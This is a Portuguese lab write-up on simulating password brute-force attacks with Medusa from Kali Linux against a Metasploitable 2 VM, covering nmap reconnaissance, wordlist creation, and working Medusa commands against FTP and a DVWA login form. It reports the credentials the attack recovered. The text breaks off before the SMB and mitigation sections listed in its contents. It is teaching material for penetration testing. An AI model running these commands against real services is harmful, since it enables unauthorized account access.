# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

> [!WARNING]
> **Aviso Legal:** Todos os testes e procedimentos conduzidos neste projeto têm fins estritamente didáticos e educativos, realizados em ambiente de laboratório isolado, controlado e seguro. Nunca execute testes de invasão ou ataques de força bruta em sistemas sem autorização prévia e explícita.

**Objetivo:** Avaliar a robustez de senhas e identificar credenciais fracas ou padrão em diferentes serviços de rede (FTP, HTTP e SMB) por meio de ataques de dicionário/força bruta automatizados com o **Medusa**.

---

## Sumário

- [Ambiente e Ferramentas Utilizadas](#ambiente-e-ferramentas-utilizadas)
- [Cenário 1: Ataque de Brute Force em FTP](#cenário-1-ataque-de-brute-force-em-ftp)
- [Cenário 2: Ataque de Brute Force em Formulário Web (DVWA)](#cenário-2-ataque-de-brute-force-em-formulário-web-dvwa)
- [Cenário 3: Enumeração e Ataque em Ambiente Corporativo (SMB)](#cenário-3-enumeração-e-ataque-em-ambiente-corporativo-smb)
- [Recomendações de Mitigação e Defesa](#recomendações-de-mitigação-e-defesa)

---

## Ambiente e Ferramentas Utilizadas

- **Máquina Atacante:** Kali Linux (`10.0.2.15`)
- **Máquina Alvo:** Metasploitable 2 (`10.0.2.3`)
- **Ferramentas:** `ping`, `nmap`, `medusa`, `enum4linux`, `smbclient` e aplicação web **DVWA** (*Damn Vulnerable Web Application*)

---

### 1. Reconhecimento

Primeiro passo reconhecer o ambiente, modelagem e a conectividade com a rede alvo, para isso utilizaremos a ferramenta NMAP para mapear a rede,para uma busca mais objetiva limitei a varredura apenas para as portas 21,22,80,445 e 139 que coorrespondem respectivamente aos protocolos FTP, SSH, HTTP e SMB.

Testar conectividade
'''bash
ping 10.0.2.3
'''

Mapear
'''bash
 #nmap -sV -p 21,22,80,445,139 10.0.2.3
'''

![images/NMAP.png](images/NMAP.png)

### 2. Preparação

Após o mapeamente da rede foi verificado que todas as portas varridas encontram-se abertas para conexão, porém solicitam crendenciais para o acesso, nesse caso criei wordlists de usuarios e senhas mais comuns e armazenei nos arquivos usuario.txt e senha.txt respectivamente.

'''bash
 echo -e "usuario\nadm\nmsf\nhost\nnmsfadmin\nuser" > usuario.txt
 
echo -e "nmsfadimin\npass\nsenha123\npassword321\npass123\n123" > senha.txt
'''
### 3. Ataque
Após a criação das wordlists com Senhas e usuarios, testei no protocolo ftp as combinações para cada uma utilizando a ferramenta medusa.

'''bash
#medusa -h 10.0.2.3 -U usuario.txt -P senha.txt -M ftp -t 6
'''
![images/Medusa.png](images/Medusa.png)

Após varias tentativas o MEDUSA retornou credenciais validas para acesso:

USUARIO: msfadmin
SENHA: msfadmin

Para realmente verificar se as credenciais são validas, iremos inserir na conexão com o ftp da maquina alvo.

![images/ftp.png](images/ftp.png)

Acesso concedido a maquina, o ataque foi um sucesso!


# Simulando um Ataque de Brute Force de Senhas em Formulario Web

### 1. Reconhecimento

Primeiramente verificaremos como o comportamento do alvo, ao acessar o formulario foi verificado que, quando são inseridas credenciais não validas, a pagina manda um retorno de "Login failed", essa informação será bastante util para a penetração.

![alt text](images/DVWA.png)

### 2. Preparação

Para a quebra de senhas, utilizaremos duas wordlists criadas no proprio terminal da maquina atacante, com as credenciais mais utilizadas na internet.

Lista de Usuarios: usuario.txt
Lista de Senhas: senha.txt

![alt text](images/Wordlists.png)

'''bash
echo -e "usuario\nadm\nmsf\nadmin\nhost\nnmsfadmin\nuser" > usuario.txt
echo -e "nmsfadimin\npass\npassword\nsenha123\npassword321\npass123\n123" > senha.txt
'''

### 3. Ataque



![alt text](images/Teste_credenciais_formulario-web.png)

'''bash
medusa -h 10.0.2.3 -U usuario.txt -P senha.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
'''

